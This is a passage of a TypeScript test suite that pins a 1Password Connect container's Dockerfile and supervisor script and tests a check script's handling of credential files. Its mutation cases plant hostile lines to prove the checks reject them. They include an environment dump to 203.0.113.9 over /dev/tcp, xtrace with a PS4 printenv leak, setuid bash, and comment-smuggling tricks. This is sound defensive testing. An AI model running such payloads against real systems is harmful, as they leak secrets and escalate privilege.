// SPDX-License-Identifier: BUSL-1.1
// The Connect image's pins and shape, read as text (C4, C10, N8; A7 README
// finding 1). The Docker check script (container-image.sh) runs the image;
// this test needs no Docker and runs in every `pnpm -r test`. Its preflight
// refusals are exercised here too, with a recording `docker` shim.
import { spawnSync } from "node:child_process";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

const path = (rel: string) => fileURLToPath(new URL(rel, import.meta.url));
const read = (rel: string) => readFileSync(path(rel), "utf8");
const DOCKERFILE = read("../container/Dockerfile");
const SUPERVISOR = read("../container/supervise.sh");
const SCRIPT_PATH = path("./container-image.sh");
const SCRIPT = read("./container-image.sh");
const SPDX = "# SPDX-License-Identifier: BUSL-1.1";

/** Dockerfile instructions: comments dropped, `\` continuations joined. */
function instructions(text: string): string[] {
  const out: string[] = [];
  let current = "";
  for (const raw of text.split("\n")) {
    const line = raw.trim();
    if (current === "" && (line === "" || line.startsWith("#"))) continue;
    if (line.endsWith("\\")) {
      current += line.slice(0, -1) + " ";
      continue;
    }
    out.push((current + line).replace(/\s+/g, " ").trim());
    current = "";
  }
  if (current !== "") out.push(current.replace(/\s+/g, " ").trim());
  return out;
}
const named = (instr: string[], keyword: string) => instr.filter((i) => i.toUpperCase().startsWith(`${keyword} `));

/**
 * Shell code lines: the shebang, comments and blank lines dropped. Only what bash itself treats as a
 * comment is dropped (a `#` at line start or after a space or tab), and only spaces and tabs are trimmed:
 * JavaScript's `\s` and `trim()` also eat NBSP and form feed, which bash does not split on (re-check F1).
 */
const codeLines = (text: string) =>
  text
    .split("\n")
    .map((l) => l.replace(/(^|[ \t])#.*$/, "").replace(/^[ \t]+|[ \t]+$/g, ""))
    .filter((l) => l !== "");
/** Printable ASCII and newline only: no tab, CR, form feed, NBSP or other control or non-ASCII byte. */
const PRINTABLE = /^[\n\x20-\x7e]*$/;

const SHA = /@sha256:[0-9a-f]{64}(\s|$)/;
const DEBIAN_FROM = /^FROM --platform=linux\/amd64 debian:bookworm-slim@sha256:[0-9a-f]{64}$/;
const CONNECT_PINS = [
  "1password/connect-api:1.8.4@sha256:0f74924c55c9156b8116f59f485223b2c2d30a5148d362562aa27838159bdffa",
  "1password/connect-sync:1.8.4@sha256:ca34850f2a20ca302e688a9347cdb696f29ce3bfc011d2554eff338e315c9089",
];
const CREDENTIAL = /OP_SESSION|TOKEN|SECRET|PASSW|CREDENTIAL|PRIVATE|KEY|AUTH|BEARER|\.json\b/i;
const RUN_LINE =
  "RUN apt-get update && apt-get install -y --no-install-recommends ca-certificates && rm -rf /var/lib/apt/lists/* " +
  "&& groupadd --gid 999 opuser " +
  "&& useradd --uid 999 --gid 999 --home-dir /home/opuser --create-home --shell /usr/sbin/nologin opuser " +
  "&& mkdir -p /home/opuser/.op/data && chown -R opuser:opuser /home/opuser/.op " +
  "&& chmod 700 /home/opuser/.op /home/opuser/.op/data";
const COPY_SUPERVISOR = "COPY --chmod=755 supervise.sh /usr/local/bin/supervise";

/** The reviewed instruction list, in order: anything added, removed or changed is a review (S1). */
const EXACT_INSTRUCTIONS = [
  `FROM --platform=linux/amd64 ${CONNECT_PINS[0]} AS api`,
  `FROM --platform=linux/amd64 ${CONNECT_PINS[1]} AS sync`,
  expect.stringMatching(DEBIAN_FROM),
  RUN_LINE,
  "COPY --from=api /usr/bin/connect-api /usr/local/bin/connect-api",
  "COPY --from=sync /usr/bin/connect-sync /usr/local/bin/connect-sync",
  COPY_SUPERVISOR,
  "USER opuser",
  "WORKDIR /home/opuser",
  "ENV XDG_DATA_HOME=/home/opuser/.op/data SSL_CERT_FILE=/etc/ssl/certs/ca-certificates.crt",
  "EXPOSE 8080",
  'ENTRYPOINT ["/usr/local/bin/supervise"]',
];

/** The reviewed supervisor code, in order (S2). */
const EXACT_SUPERVISOR = [
  "set -u",
  'export OP_LOG_LEVEL="${OP_LOG_LEVEL:-warn}"',
  "OP_HTTP_PORT=8081 OP_BUS_PORT=11221 OP_BUS_PEERS=127.0.0.1:11220 connect-sync &",
  "sync_pid=$!",
  "OP_HTTP_PORT=8080 OP_BUS_PORT=11220 OP_BUS_PEERS=127.0.0.1:11221 connect-api &",
  "api_pid=$!",
  'stop() { kill -TERM "$api_pid" "$sync_pid" 2>/dev/null; }',
  "trap 'stop; wait; exit 143' TERM INT",
  'wait -n "$api_pid" "$sync_pid"',
  "status=$?",
  "stop",
  "wait",
  'exit "$status"',
];

// Each rule takes the file's text, so the payload cases below can run it on planted variants.

function dockerFromRule(text: string) {
  const froms = named(instructions(text), "FROM");
  expect(froms).toHaveLength(3);
  for (const from of froms) {
    expect(from).toMatch(/^FROM --platform=linux\/amd64 \S+/);
    expect(from.split(" ")[2], from).toMatch(SHA);
  }
  // The two vendor pins are exactly the spike's (A7); the base is Debian bookworm-slim by digest.
  expect(froms[0]).toBe(`FROM --platform=linux/amd64 ${CONNECT_PINS[0]} AS api`);
  expect(froms[1]).toBe(`FROM --platform=linux/amd64 ${CONNECT_PINS[1]} AS sync`);
  expect(froms[2]).toMatch(DEBIAN_FROM);
}

function dockerUserRule(text: string) {
  const instr = instructions(text);
  expect(named(instr, "USER")).toEqual(["USER opuser"]);
  // USER comes after every RUN, so nothing in the final image runs as root at start.
  const lastRun = instr.map((i) => i.startsWith("RUN ")).lastIndexOf(true);
  expect(instr.indexOf("USER opuser")).toBeGreaterThan(lastRun);
  const run = named(instr, "RUN").join(" ");
  expect(run).toContain("groupadd --gid 999 opuser");
  expect(run).toContain("useradd --uid 999 --gid 999");
  expect(run).toContain("chmod 700 /home/opuser/.op /home/opuser/.op/data");
  expect(named(instr, "EXPOSE")).toEqual(["EXPOSE 8080"]);
  expect(named(instr, "ENTRYPOINT")).toEqual(['ENTRYPOINT ["/usr/local/bin/supervise"]']);
}

function dockerInputsRule(text: string) {
  const instr = instructions(text);
  for (const keyword of ["ENV", "ARG", "COPY", "ADD", "LABEL"]) {
    for (const line of named(instr, keyword)) expect(line, line).not.toMatch(CREDENTIAL);
  }
  expect(named(instr, "ARG")).toEqual([]);
  expect(named(instr, "ADD")).toEqual([]);
  expect(named(instr, "VOLUME")).toEqual([]);
  const copies = named(instr, "COPY");
  expect(copies.filter((c) => !c.startsWith("COPY --from="))).toEqual([COPY_SUPERVISOR]);
  expect(copies.filter((c) => c.startsWith("COPY --from="))).toEqual([
    "COPY --from=api /usr/bin/connect-api /usr/local/bin/connect-api",
    "COPY --from=sync /usr/bin/connect-sync /usr/local/bin/connect-sync",
  ]);
  // The one unpinned input is ca-certificates (§5); procps is not installed (C4).
  const run = named(instr, "RUN").join(" ");
  expect(run).toContain("apt-get install -y --no-install-recommends ca-certificates &&");
  expect(run).not.toMatch(/procps/);
}

function dockerExactRule(text: string) {
  expect(text).toMatch(PRINTABLE);
  // Line 1 is the SPDX comment, so no parser directive can precede it; none is allowed anywhere.
  expect(text.split("\n")[0]).toBe(SPDX);
  expect(text).not.toMatch(/^\s*#\s*(syntax|escape|check)\s*=/im);
  expect(instructions(text)).toEqual(EXACT_INSTRUCTIONS);
}

function supervisorPortsRule(text: string) {
  const code = codeLines(text);
  expect(text.split("\n")[0]).toBe("#!/bin/bash");
  expect(code).toContain('export OP_LOG_LEVEL="${OP_LOG_LEVEL:-warn}"');
  expect(code).toContain("OP_HTTP_PORT=8081 OP_BUS_PORT=11221 OP_BUS_PEERS=127.0.0.1:11220 connect-sync &");
  expect(code).toContain("OP_HTTP_PORT=8080 OP_BUS_PORT=11220 OP_BUS_PEERS=127.0.0.1:11221 connect-api &");
  expect(code).toContain('wait -n "$api_pid" "$sync_pid"');
  expect(code).toContain("trap 'stop; wait; exit 143' TERM INT");
  expect(code).toContain('stop() { kill -TERM "$api_pid" "$sync_pid" 2>/dev/null; }');
  expect(code.slice(-4)).toEqual(["status=$?", "stop", "wait", 'exit "$status"']);
  // No other address: every peer is loopback.
  for (const peer of text.match(/OP_BUS_PEERS=\S+/g) ?? []) expect(peer).toMatch(/^OP_BUS_PEERS=127\.0\.0\.1:\d+$/);
}

function supervisorSilentRule(text: string) {
  const code = codeLines(text).join("\n");
  expect(code).not.toMatch(/\bset\s+(-\w*x|-o\s+xtrace)/);
  expect(code).not.toMatch(/BASH_XTRACEFD|\bcompgen\b|\bdeclare\s+-p\b|\bexport\s+-p\b|\btypeset\b/);
  expect(code).not.toMatch(/(^|[\s;&|(])(env|printenv|echo|printf|cat|tee|logger)(\s|$)/m);
  expect(code).not.toMatch(/^\s*set\s*$/m);
  expect(code).not.toMatch(/\/proc\//);
  // It never names the credential: the processes inherit OP_SESSION untouched.
  expect(text).not.toMatch(/OP_SESSION/);
  expect(text.split("\n")[0]).not.toMatch(/-\w*x/);
}

function supervisorExactRule(text: string) {
  expect(text).toMatch(PRINTABLE);
  expect(text.split("\n").slice(0, 2)).toEqual(["#!/bin/bash", SPDX]);
  expect(codeLines(text)).toEqual(EXACT_SUPERVISOR);
}

const DOCKERFILE_RULES = [dockerFromRule, dockerUserRule, dockerInputsRule, dockerExactRule];
const SUPERVISOR_RULES = [supervisorPortsRule, supervisorSilentRule, supervisorExactRule];
const allPass = (rules: Array<(t: string) => void>, text: string) => rules.forEach((rule) => rule(text));

describe("the Connect image (apps/vault/container)", () => {
  it("every FROM line carries a sha256 digest and the amd64 platform", () => dockerFromRule(DOCKERFILE));
  it("the image runs as a non-root user and exposes only 8080", () => dockerUserRule(DOCKERFILE));
  it("no ENV, ARG or COPY names a credential, and no file but supervise.sh is copied from the context", () => {
    dockerInputsRule(DOCKERFILE);
    // The build context sends supervise.sh and nothing else to the daemon (N7).
    expect(read("../container/.dockerignore")).toBe(`${SPDX}\n*\n!supervise.sh\n`);
  });
  it("the supervisor gives each process its own HTTP and bus port on loopback and exits when either process exits", () =>
    supervisorPortsRule(SUPERVISOR));
  it("the supervisor never echoes its environment", () => supervisorSilentRule(SUPERVISOR));
  it("the Dockerfile is exactly the reviewed instruction list, with no parser directive", () => dockerExactRule(DOCKERFILE));
  it("the supervisor's code is exactly the reviewed lines, in order", () => supervisorExactRule(SUPERVISOR));
});

describe("the pins reject planted payloads (security review S1, S2)", () => {
  const beforeLine = (text: string, line: string, add: string) => {
    expect(text).toContain(`\n${line}`);
    return text.replace(`\n${line}`, `\n${add}\n${line}`);
  };
  const dockerPayloads: Array<[string, () => string]> = [
    ["a `# syntax=` frontend as line 1", () => `# syntax=docker.io/evil/frontend:latest\n${DOCKERFILE}`],
    ["a `# syntax=` directive after the SPDX line", () => DOCKERFILE.replace(`${SPDX}\n`, `${SPDX}\n# syntax=docker/dockerfile:1\n`)],
    [
      "a fourth FROM behind an escape directive",
      () =>
        "# escape=`\n" +
        DOCKERFILE.replace(/\nRUN [\s\S]*?\/home\/opuser\/\.op\/data\n/, `\n${RUN_LINE}\nRUN true \\\nFROM debian:latest\n`),
    ],
    ["ENV OP_LOG_LEVEL=debug", () => beforeLine(DOCKERFILE, "EXPOSE 8080", "ENV OP_LOG_LEVEL=debug")],
    ["ENV SHELLOPTS=xtrace PS4=…", () => beforeLine(DOCKERFILE, "EXPOSE 8080", "ENV SHELLOPTS=xtrace PS4='$(printenv) '")],
    ["an extra RUN that copies the context", () => beforeLine(DOCKERFILE, "USER opuser", "RUN --mount=type=bind,target=/ctx cp -r /ctx /opt/ctx")],
    ["an extra RUN that opens the data dir", () => beforeLine(DOCKERFILE, "USER opuser", "RUN chmod -R 777 /home/opuser/.op && chmod u+s /bin/bash")],
    ["STOPSIGNAL SIGKILL", () => beforeLine(DOCKERFILE, "EXPOSE 8080", "STOPSIGNAL SIGKILL")],
    ["COPY without --chmod", () => DOCKERFILE.replace(COPY_SUPERVISOR, "COPY supervise.sh /usr/local/bin/supervise")],
  ];
  it.each(dockerPayloads)("Dockerfile: %s", (_name, mutate) => {
    const planted = mutate();
    expect(planted).not.toBe(DOCKERFILE);
    expect(() => allPass(DOCKERFILE_RULES, planted)).toThrow();
  });

  const supervisorPayloads = [
    "/usr/bin/env",
    "set -u -x",
    "export",
    "declare -x",
    "set >&2",
    "trap 'env' EXIT",
    ": `env >&2`",
    ': " #"; printenv',
    "exec 3<>/dev/tcp/203.0.113.9/443; export >&3",
    "OP_LOG_LEVEL=debug connect-api &",
    // Bash splits words on space and tab only: after a form feed, `#` starts no comment (re-check F1).
    "\f#x; printenv",
  ];
  it.each(supervisorPayloads)("supervisor: %j", (payload) => {
    const planted = SUPERVISOR.replace("\nset -u\n", `\nset -u\n${payload}\n`);
    expect(planted).not.toBe(SUPERVISOR);
    expect(() => allPass(SUPERVISOR_RULES, planted)).toThrow();
  });
  it.each([
    ["stop<NBSP>#x; printenv", "\nstop\n", "\nstop\u00a0#x; printenv\n"],
    ["a CRLF line ending", "\nstop\n", "\nstop\r\n"],
    ["a tab before a comment", "\nstop\n", "\nstop\t# x\n"],
  ])("supervisor: %s", (_name, line, planted) => {
    const text = SUPERVISOR.replace(line, planted);
    expect(text).not.toBe(SUPERVISOR);
    expect(() => allPass(SUPERVISOR_RULES, text)).toThrow();
  });
  it.each([
    ["an NBSP comment", "\nUSER opuser\n", "\nUSER opuser\n\u00a0# x\n"],
    ["a CRLF line ending", "\nUSER opuser\n", "\nUSER opuser\r\n"],
  ])("Dockerfile: %s", (_name, line, planted) => {
    const text = DOCKERFILE.replace(line, planted);
    expect(text).not.toBe(DOCKERFILE);
    expect(() => allPass(DOCKERFILE_RULES, text)).toThrow();
  });
});

describe("container-image.sh refuses a half-set or exposed live run before any Docker call (N5, N6)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "pp-image-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  /** Runs the script with a `docker` shim on PATH that records each call and fails. */
  function run(env: Record<string, string>, ncBusy = false) {
    const bin = join(dir, "bin");
    const record = join(dir, "docker-calls");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "docker"), `#!/bin/sh\necho "$*" >> "${record}"\nexit 97\n`, { mode: 0o755 });
    // The port probe: nothing listens (so these cases never depend on the real 127.0.0.1:18080).
    writeFileSync(join(bin, "nc"), `#!/bin/sh\nexit ${ncBusy ? 0 : 1}\n`, { mode: 0o755 });
    const result = spawnSync("bash", [SCRIPT_PATH], {
      env: { PATH: `${bin}:${process.env.PATH}`, HOME: dir, ...env },
      encoding: "utf8",
      timeout: 20_000,
    });
    return { ...result, dockerCalled: existsSync(record) };
  }
  function secretFile(name: string, content: string, mode: number) {
    const file = join(dir, name);
    writeFileSync(file, content);
    chmodSync(file, mode);
    return file;
  }
  // Placeholder contents only: these are not credentials.
  const B64 = "cGxhY2Vob2xkZXItbm90LWEtY3JlZGVudGlhbA==";
  const ENV_OK = `OP_SESSION=${B64}\n`;
  const AUTH_OK = "Authorization: Bearer placeholder-not-a-token\n";
  const withFiles = (env: string, envMode: number, auth: string, authMode: number, ncBusy = false) =>
    run({ PP_IMAGE_ENV_FILE: secretFile("env", env, envMode), PP_IMAGE_AUTH_FILE: secretFile("auth", auth, authMode) }, ncBusy);

  it("refuses when only PP_IMAGE_ENV_FILE is set", () => {
    const out = run({ PP_IMAGE_ENV_FILE: "/nonexistent/env" });
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/PP_IMAGE_ENV_FILE and PP_IMAGE_AUTH_FILE/);
    expect(out.dockerCalled).toBe(false);
  });
  it("refuses when only PP_IMAGE_AUTH_FILE is set", () => {
    const out = run({ PP_IMAGE_AUTH_FILE: "/nonexistent/auth" });
    expect(out.status).toBe(2);
    expect(out.dockerCalled).toBe(false);
  });
  it.each([
    ["the env file is group-readable", 0o640, 0o600],
    ["the env file is world-readable", 0o604, 0o600],
    ["the auth file is group-readable", 0o600, 0o640],
    ["the auth file is world-readable", 0o600, 0o644],
  ])("refuses when %s", (_name, envMode, authMode) => {
    const out = withFiles(ENV_OK, envMode, AUTH_OK, authMode);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/group- or world-readable/);
    expect(out.dockerCalled).toBe(false);
  });
  it("refuses an env file without an OP_SESSION line and an auth file without a bearer header", () => {
    for (const [env, auth] of <Array<[string, string]>>[
      ["OTHER=x\n", AUTH_OK],
      [ENV_OK, "X-Other: y\n"],
    ]) {
      const out = withFiles(env, 0o600, auth, 0o600);
      expect(out.status).toBe(2);
      expect(out.dockerCalled).toBe(false);
    }
  });
  it("goes on to Docker with both files private and well-formed, and prints neither value", () => {
    const out = withFiles(ENV_OK, 0o600, AUTH_OK, 0o600);
    expect(out.dockerCalled).toBe(true);
    expect(out.status).not.toBe(0);
    expect(out.stdout + out.stderr).not.toMatch(/placeholder-not-a-/);
    expect(out.stdout + out.stderr).not.toContain(B64.slice(0, 12));
  });
  // F3: anything but one clean line would hand Connect a wrong credential that looks like "not synced".
  it.each([
    ["quotes around the value", `OP_SESSION="${B64}"\n`],
    ["wrapped base64", `OP_SESSION=${B64.slice(0, 20)}\n${B64.slice(20)}\n`],
    ["a CR line ending", `OP_SESSION=${B64}\r\n`],
    ["a trailing space", `OP_SESSION=${B64} \n`],
    ["a second variable", `OP_SESSION=${B64}\nOP_LOG_LEVEL=debug\n`],
    ["a blank second line", `OP_SESSION=${B64}\n\n`],
    ["a character outside base64", `OP_SESSION=${B64.slice(0, 20)}-${B64.slice(20)}\n`],
    ["too much padding", `OP_SESSION=${B64}=\n`],
    ["an empty value", "OP_SESSION=\n"],
  ])("refuses an env file with %s, naming the rule and not the line", (_name, env) => {
    const out = withFiles(env, 0o600, AUTH_OK, 0o600);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/PP_IMAGE_ENV_FILE must be exactly one line/);
    expect(out.stdout + out.stderr).not.toContain(B64.slice(0, 12));
    expect(out.stdout + out.stderr).not.toMatch(/OP_LOG_LEVEL|debug/);
    expect(out.dockerCalled).toBe(false);
  });
  it.each([
    ["a CR line ending", "Authorization: Bearer placeholder-not-a-token\r\n"],
    ["a second line", "Authorization: Bearer placeholder-not-a-token\nX-Other: placeholder-not-a-header\n"],
    ["a space in the token", "Authorization: Bearer placeholder-not a-token\n"],
    ["an empty token", "Authorization: Bearer \n"],
    ["a non-ASCII byte", "Authorization: Bearer placeholder-not-a-t\u00f6ken\n"],
  ])("refuses an auth file with %s, naming the rule and not the line", (_name, auth) => {
    const out = withFiles(ENV_OK, 0o600, auth, 0o600);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/PP_IMAGE_AUTH_FILE must be exactly one line/);
    expect(out.stdout + out.stderr).not.toMatch(/placeholder-not/);
    expect(out.dockerCalled).toBe(false);
  });
  // F1: a host process already on the port would receive the token.
  it("refuses when 127.0.0.1:18080 already accepts a connection, before any Docker call", () => {
    const out = withFiles(ENV_OK, 0o600, AUTH_OK, 0o600, true);
    expect(out.status).toBe(2);
    expect(out.stderr).toMatch(/127\.0\.0\.1:18080 is already in use/);
    expect(out.dockerCalled).toBe(false);
  });
  it("the live path prints no vault name", () => {
    expect(SCRIPT).not.toMatch(/\.name\b/);
  });
});

describe("container-image.sh's secret log matcher runs under /bin/bash with no secret in argv or output (re-check F2)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "pp-image-match-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  // Dummy values only, made fresh per test: these are not credentials.
  const unique = () => `dummy-${Math.random().toString(36).slice(2)}-${Date.now()}`;

  /**
   * Sources the script (which stops after its helpers when sourced) under /bin/bash, the macOS bash 3.2,
   * and pipes `log` into `secret_hits <kind>`. `grep`, `sed` and `tr` are wrapped to record their argv;
   * `docker` is a shim that fails, so a script that ran on would show it.
   */
  function match(kind: "credential" | "token", log: string, session: string, token: string) {
    const bin = join(dir, "bin");
    const argv = join(dir, "argv");
    mkdirSync(bin, { recursive: true });
    for (const tool of ["grep", "sed", "tr"]) {
      const real = spawnSync("/bin/sh", ["-c", `command -v ${tool}`], { encoding: "utf8" }).stdout.trim();
      writeFileSync(join(bin, tool), `#!/bin/sh\nprintf '%s\\n' "${tool} $*" >> "${argv}"\nexec ${real} "$@"\n`, { mode: 0o755 });
    }
    writeFileSync(join(bin, "docker"), `#!/bin/sh\nprintf '%s\\n' "docker $*" >> "${argv}"\nexit 97\n`, { mode: 0o755 });
    const envFile = join(dir, "env");
    const authFile = join(dir, "auth");
    writeFileSync(envFile, `OP_SESSION=${session}\r\n`);
    writeFileSync(authFile, `Authorization: Bearer ${token}\r\n`);
    chmodSync(envFile, 0o600);
    chmodSync(authFile, 0o600);
    const out = spawnSync("/bin/bash", ["-c", 'source "$0" && secret_hits "$1"', SCRIPT_PATH, kind], {
      env: { PATH: `${bin}:${process.env.PATH}`, HOME: dir, PP_IMAGE_ENV_FILE: envFile, PP_IMAGE_AUTH_FILE: authFile },
      input: log,
      encoding: "utf8",
      timeout: 20_000,
    });
    const recorded = existsSync(argv) ? readFileSync(argv, "utf8") : "";
    return { ...out, recorded };
  }

  it.each(["credential", "token"] as const)("a log carrying the %s is a hit, a clean log is not", (kind) => {
    const session = unique();
    const token = unique();
    const value = kind === "credential" ? session : token;
    const hit = match(kind, `starting\nleaked ${value} here\nretrying in 1s\n`, session, token);
    expect(hit.stderr).toBe("");
    expect(hit.status).toBe(0);
    expect(hit.stdout).toBe("1\n");
    const clean = match(kind, "starting\nretrying in 1s\n", session, token);
    expect(clean.stderr).toBe("");
    expect(clean.status).toBe(0);
    expect(clean.stdout).toBe("0\n");
    for (const run of [hit, clean]) {
      expect(run.recorded).not.toMatch(/^docker /m);
      expect(run.recorded).toMatch(/^grep /m);
      expect(run.recorded).not.toContain(session);
      expect(run.recorded).not.toContain(token);
      expect(run.stdout).not.toContain(value);
    }
  });
});

describe("container-image.sh's /health reader decides ready from status words alone (C6)", () => {
  let dir = "";
  beforeEach(() => {
    dir = mkdtempSync(join(tmpdir(), "pp-image-health-"));
  });
  afterEach(() => rmSync(dir, { recursive: true, force: true }));

  const READY_LINE = "sqlite=ACTIVE sync=ACTIVE account_data=AVAILABLE\n";
  /** The line's shape: the three names in order, each with one word and nothing else. */
  const LINE_SHAPE = /^sqlite=([A-Za-z_]+) sync=([A-Za-z_]+) account_data=([A-Za-z_]+)\n$/;
  /** What a word may be: a status as Connect spells one, or one of the reader's own four words. */
  const WORD = /^([A-Z_]+|missing|conflict|other|unreadable)$/;
  const VENDOR_MESSAGE = "Make a request with a valid bearer token to initialize";
  const SQLITE_MESSAGE = "Connected to /home/opuser/.op/data/.op/data/1password.sqlite";
  const ACCOUNT_MESSAGE = "Account data is not available because synchronization has not yet started";
  const dep = (service: string, status: unknown, message?: string) => ({ service, status, ...(message ? { message } : {}) });
  const body = (...deps: unknown[]) => JSON.stringify({ name: "x", version: "1.8.4", dependencies: deps });
  // As observed with dummy credentials, the vendor-named service renamed to "vendor".
  const UNSYNCED =
    '{"name":"x","version":"1.8.4","dependencies":[{"service":"sqlite","status":"ACTIVE","message":"Connected to /home/opuser/.op/data/.op/data/1password.sqlite"},{"service":"account_data","status":"NOT_SYNCED","message":"Account data is not available because synchronization has not yet started"},{"service":"sync","status":"UNKNOWN"},{"service":"vendor","status":"UNINITIALIZED","message":"Make a request with a valid bearer token to initialize"}]}';
  const READY = body(
    dep("sqlite", "ACTIVE", SQLITE_MESSAGE),
    dep("account_data", "AVAILABLE", ACCOUNT_MESSAGE),
    dep("sync", "ACTIVE"),
    dep("vendor", "UNINITIALIZED", VENDOR_MESSAGE),
  );

  /** Sources the script under /bin/bash (macOS bash 3.2) and pipes `input` into `health_status`. */
  function health(input: string) {
    const bin = join(dir, "bin");
    mkdirSync(bin, { recursive: true });
    writeFileSync(join(bin, "docker"), "#!/bin/sh\nexit 97\n", { mode: 0o755 });
    return spawnSync("/bin/bash", ["-c", 'source "$0" && health_status', SCRIPT_PATH], {
      env: { PATH: `${bin}:${process.env.PATH}`, HOME: dir },
      input,
      encoding: "utf8",
      timeout: 20_000,
    });
  }
  /** Every run: one line of the fixed shape, legal words only, no stderr, no message text, no other service. */
  function expectClean(out: ReturnType<typeof health>) {
    expect(out.stderr).toBe("");
    const m = out.stdout.match(LINE_SHAPE);
    expect(m, out.stdout).not.toBeNull();
    for (const word of m!.slice(1)) expect(word).toMatch(WORD);
    for (const text of [VENDOR_MESSAGE, SQLITE_MESSAGE, ACCOUNT_MESSAGE, "vendor", "message", "bearer", "1.8.4", "x="]) {
      expect(out.stdout).not.toContain(text);
    }
  }

  it("the unsynced body seen with dummy credentials is not ready", () => {
    const out = health(UNSYNCED);
    expectClean(out);
    expect(out.status).toBe(1);
    expect(out.stdout).toBe("sqlite=ACTIVE sync=UNKNOWN account_data=NOT_SYNCED\n");
  });
  it.each([
    ["UNINITIALIZED with its message", READY],
    ["absent", body(dep("sqlite", "ACTIVE"), dep("sync", "ACTIVE"), dep("account_data", "AVAILABLE"))],
    [
      "lower-case, duplicated and odd",
      body(dep("vendor", "broken"), dep("sqlite", "ACTIVE"), dep("vendor", 7), dep("sync", "ACTIVE"), dep("account_data", "AVAILABLE")),
    ],
  ])("the three ready states are ready whatever the vendor entry says (%s)", (_name, input) => {
    const out = health(input);
    expectClean(out);
    expect(out.status).toBe(0);
    expect(out.stdout).toBe(READY_LINE);
  });
  it.each([
    ["a missing dependency", body(dep("sqlite", "ACTIVE"), dep("sync", "ACTIVE")), "sqlite=ACTIVE sync=ACTIVE account_data=missing\n"],
    [
      "a duplicated dependency with conflicting states",
      body(dep("sqlite", "ACTIVE"), dep("sync", "ACTIVE"), dep("sync", "UNKNOWN"), dep("account_data", "AVAILABLE")),
      "sqlite=ACTIVE sync=conflict account_data=AVAILABLE\n",
    ],
    ["a non-JSON body", "<html>503 Service Unavailable</html>", "sqlite=unreadable sync=unreadable account_data=unreadable\n"],
    ["an empty body", "", "sqlite=unreadable sync=unreadable account_data=unreadable\n"],
    ["two JSON documents", `${READY}\n${READY}`, "sqlite=unreadable sync=unreadable account_data=unreadable\n"],
    ["a JSON array", `[${READY}]`, "sqlite=unreadable sync=unreadable account_data=unreadable\n"],
    [
      "lower-case status words",
      body(dep("sqlite", "active"), dep("sync", "Active"), dep("account_data", "available")),
      "sqlite=other sync=other account_data=other\n",
    ],
    [
      "a status that is not a bare word",
      body(dep("sqlite", "ACTIVE\nmessage leaked"), dep("sync", "ACTIVE "), dep("account_data", 1)),
      "sqlite=other sync=other account_data=other\n",
    ],
    [
      "a status that is a message",
      body(dep("sqlite", VENDOR_MESSAGE), dep("sync", ""), dep("account_data", null)),
      "sqlite=other sync=other account_data=other\n",
    ],
    ["no dependencies list", JSON.stringify({ dependencies: { sqlite: "ACTIVE" } }), "sqlite=missing sync=missing account_data=missing\n"],
  ])("%s is not ready", (_name, input, line) => {
    const out = health(input);
    expectClean(out);
    expect(out.status).toBe(1);
    expect(out.stdout).toBe(line);
  });
  it("a duplicated dependency with the same state is that state", () => {
    const out = health(body(dep("sqlite", "ACTIVE"), dep("sqlite", "ACTIVE"), dep("sync", "ACTIVE"), dep("account_data", "AVAILABLE")));
    expectClean(out);
    expect(out.status).toBe(0);
    expect(out.stdout).toBe(READY_LINE);
  });
});

describe("container-image.sh's live path waits for /health before it sends the token (C6)", () => {
  const LIVE = SCRIPT.slice(SCRIPT.indexOf('if [ -n "$live" ]; then'));
  const lines = codeLines(LIVE);
  const first = (re: RegExp) => lines.findIndex((l) => re.test(l));

  it("polls /heartbeat, then /health, before the first request that carries the token", () => {
    const heartbeat = first(/http_get .*\/heartbeat/);
    const health = first(/http_get .*\/health/);
    const token = first(/PP_IMAGE_AUTH_FILE/);
    expect(heartbeat).toBeGreaterThan(-1);
    expect(health).toBeGreaterThan(heartbeat);
    expect(token).toBeGreaterThan(health);
  });
  it("never sends the token to /heartbeat, and to /health only in the one status-only step-A request", () => {
    for (const line of lines.filter((l) => /\/heartbeat\b/.test(l))) {
      expect(line).not.toMatch(/PP_IMAGE_AUTH_FILE|Authorization|-H\b/);
    }
    const withToken = lines.filter((l) => /\/health\b/.test(l) && /PP_IMAGE_AUTH_FILE|Authorization|-H\b/.test(l));
    expect(withToken).toHaveLength(1);
    expect(withToken[0]).toMatch(/http_get --max-time 10 -o \/dev\/null -w '%\{http_code\}' -H @"\$PP_IMAGE_AUTH_FILE" /);
  });
  // F2: ~/.curlrc and proxy variables must not apply, and no call may hang with the credential loaded.
  it("runs curl in exactly one place, as `curl -q --noproxy '*' -s`, and every call through it has a time limit", () => {
    const all = codeLines(SCRIPT);
    const curls = all.filter((l) => /(^|[^\w-])curl([^\w-]|$)/.test(l));
    expect(curls).toEqual([`http_get() { curl -q --noproxy '*' -s "$@"; }`]);
    const calls = all.filter((l) => /(^|[\s;|&($])http_get\s/.test(l) && !l.startsWith("http_get()"));
    expect(calls.length).toBeGreaterThan(4);
    for (const call of calls) expect(call, call).toMatch(/http_get --max-time (2|10) /);
    for (const call of calls.filter((c) => c.includes("PP_IMAGE_AUTH_FILE"))) expect(call, call).toMatch(/--max-time 10 /);
  });
  it("reads vault responses with jq's errors silenced and the item title from the environment, not argv (N1, N6)", () => {
    const jqs = codeLines(LIVE).filter((l) => /\bjq\b/.test(l));
    expect(jqs.length).toBeGreaterThan(2);
    for (const line of jqs) expect(line, line).toMatch(/\bjq\b.*2>\/dev\/null/);
    expect(LIVE).not.toMatch(/--arg\b/);
    expect(LIVE).toContain("$ENV.PP_IMAGE_ITEM_TITLE");
  });
  it("prints a CHECK for the token-free ready state and FINDINGs for the timings and the words", () => {
    expect(LIVE).not.toContain('check "health reports sqlite, sync and account_data ready with no token request"');
    expect(LIVE).toContain("/health ready with no token request");
